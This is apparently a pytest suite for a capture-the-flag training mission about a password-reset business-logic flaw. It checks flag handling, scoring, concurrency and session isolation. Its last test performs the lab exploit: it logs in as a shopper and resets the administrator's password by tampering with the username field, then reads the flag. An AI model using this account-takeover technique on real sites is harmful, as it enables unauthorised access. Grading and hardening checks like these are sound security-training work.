import os, re, tempfile, threading, urllib.request, urllib.error
os.environ["MISSION_DB"] = os.path.join(tempfile.mkdtemp(), "t27.db")
os.environ["MISSION_API_SECRET"] = "test-secret"
import pytest
from fastapi.testclient import TestClient
import labutil, main, docker_lab, db

client = TestClient(main.app)
P = "/api/m27"
FLAG_RE = re.compile(r"^YOJO_BIZLOGIC_PWRESET_\d{6}$")
FLAGS = {}


def login(e):
    return {"Authorization": "Bearer " + client.post(f"{P}/auth", json={"email": e}).json()["token"]}


@pytest.fixture
def fake_docker(monkeypatch):
    live = set()
    def start(sid, eh, m="x", code="", env=None, host=""):
        live.add(sid); FLAGS[sid] = code
        return (f"c-{sid}", f"n-{sid}", host)
    monkeypatch.setattr(docker_lab, "start", start)
    monkeypatch.setattr(docker_lab, "stop", lambda sid: live.discard(sid))
    monkeypatch.setattr(docker_lab, "is_running", lambda sid: sid in live)
    return live


def start(h):
    return client.post(f"{P}/session/start", headers=h).json()


def submit(h, sid, f):
    return client.post(f"{P}/submit", headers=h, json={"session_id": sid, "answer": f})


def test_reward_and_flag_format(fake_docker):
    assert db.MAX_XP["BIZ-05"] == 100
    s = start(login("a27@x.io"))
    assert s["host"].startswith("biz-05-") and FLAG_RE.match(FLAGS[s["session_id"]])


def test_correct_flag_awards_once(fake_docker):
    h = login("ok27@x.io"); s = start(h); sid, flag = s["session_id"], FLAGS[s["session_id"]]
    r = submit(h, sid, f"  {flag}\n").json()
    assert r["accepted"] and r["awarded"] == 100 and r["progress"]["xp"] == 100
    assert submit(h, sid, flag).json()["awarded"] == 0
    assert client.get(f"{P}/progress", headers=login("ok27@x.io")).json()["completed"]


@pytest.mark.parametrize("mut", [lambda f: f.upper() if f.islower() else f.lower(), lambda f: f[:-1], lambda f: f + "0", lambda f: "YOJO_BIZLOGIC_PWRESET_000000", lambda f: "nope"])
def test_wrong_flags_nothing(fake_docker, mut):
    h = login(f"w27{id(mut)}@x.io"); s = start(h)
    if mut(FLAGS[s["session_id"]]) == FLAGS[s["session_id"]]:
        pytest.skip("mutation noop")
    r = submit(h, s["session_id"], mut(FLAGS[s["session_id"]])).json()
    assert not r["accepted"] and r["awarded"] == 0 and r["progress"]["xp"] == 0


def test_concurrent_once(fake_docker):
    h = login("c27@x.io"); s = start(h); flag = FLAGS[s["session_id"]]
    out = []
    ts = [threading.Thread(target=lambda: out.append(submit(h, s["session_id"], flag).json()["awarded"])) for _ in range(8)]
    [t.start() for t in ts]; [t.join() for t in ts]
    assert sum(out) == 100


def test_isolation_and_no_leak(fake_docker):
    a, b = login("ia27@x.io"), login("ib27@x.io")
    sa, sb = start(a), start(b)
    assert submit(b, sb["session_id"], FLAGS[sa["session_id"]]).json()["accepted"] is False
    assert submit(b, sa["session_id"], FLAGS[sa["session_id"]]).status_code == 404
    assert client.post(f"{P}/submit", json={"session_id": sa["session_id"], "answer": "x"}).status_code == 401
    flag = FLAGS[sa["session_id"]]
    body = str(sa) + client.get(f"{P}/mission", headers=a).text + client.get(f"{P}/progress", headers=a).text
    assert flag not in body and flag.split("_")[-1] not in body


def test_docker_down(monkeypatch):
    monkeypatch.setattr(docker_lab, "start", lambda *a, **k: (_ for _ in ()).throw(docker_lab.DockerUnavailable()))
    assert client.post(f"{P}/session/start", headers=login("d27@x.io")).status_code == 503


@pytest.mark.docker
def test_real_lab_exploit_and_hardening():
    sid = "abcdef272727"
    flag = main.make_flag("YOJO_BIZLOGIC_PWRESET_")
    h = labutil.host(sid, "biz-05")
    try:
        name, net, _ = docker_lab.start(sid, "t", "BIZ-05", flag, None, host=h)
    except docker_lab.DockerUnavailable:
        pytest.skip("docker not available")
    try:
        import docker
        hc = docker.from_env().containers.get(name).attrs["HostConfig"]
        assert not hc["Privileged"] and hc["ReadonlyRootfs"] and not hc["PortBindings"]

        # login as the shopper
        _, _, ck = labutil.req(h, "/login", "POST", "username=shopper1&password=Tulip42!")
        assert ck
        # shopper cannot reach /admin and that page never leaks the flag for them
        st, forbidden, _ = labutil.req(h, "/admin", "GET", cookie=ck)
        assert st == 403 and flag not in forbidden
        # exploit: reset the administrator password via the client username field
        labutil.req(h, "/my-account/change-password", "POST",
                    "username=administrator&new-password=TakeOver99!", ck)
        _, _, ck2 = labutil.req(h, "/login", "POST", "username=administrator&password=TakeOver99!")
        assert ck2
        _, win, _ = labutil.req(h, "/admin", "GET", cookie=ck2)
        assert f"FLAG: {flag}" in win
    finally:
        docker_lab.stop(sid)
